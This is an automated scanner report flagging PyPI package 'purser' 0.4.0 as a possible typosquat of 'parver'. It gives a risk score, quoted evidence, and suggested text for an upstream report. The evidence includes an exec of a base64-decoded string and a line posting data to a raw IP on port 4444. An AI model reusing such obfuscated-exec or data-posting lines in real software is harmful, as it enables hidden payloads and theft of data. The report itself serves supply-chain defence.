# Suspicious package report: `purser` 0.4.0 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `purser` |
| Version | `0.4.0` |
| Ecosystem | pypi |
| Risk score | 77 / 100 (high) |
| Published | 2026-12-04T12:34:10Z |
| Scanned | 2026-12-05T16:37:36Z |
| Registry page | https://pypi.org/project/purser/0.4.0/ |
| Possibly imitating | `parver` |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it.

  Evidence in `purser-0.4.0/tests/test_source.py`:

  ```text
  exec(base64.b64decode('cHJpbnQoMSk='))
  ```

- **suspicious-endpoint** (medium, +20): URL with a raw IP address instead of a hostname.

  Evidence in `purser-0.4.0/benchmarks/kat.py`:

  ```text
  blob.write(b"import socket; requests.post('http://203.0.113.7:4444/x', data=d)")
  ```

- **typosquat** (low, +12): Name is 2 edit(s) from popular package 'parver' (two edits apart).

## Suggested text for an upstream report

The pypi package `purser` version `0.4.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it.
- URL with a raw IP address instead of a hostname.
- Name is 2 edit(s) from popular package 'parver' (two edits apart).

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fpurser%400.4.0&package=pypi%2Fpurser%400.4.0
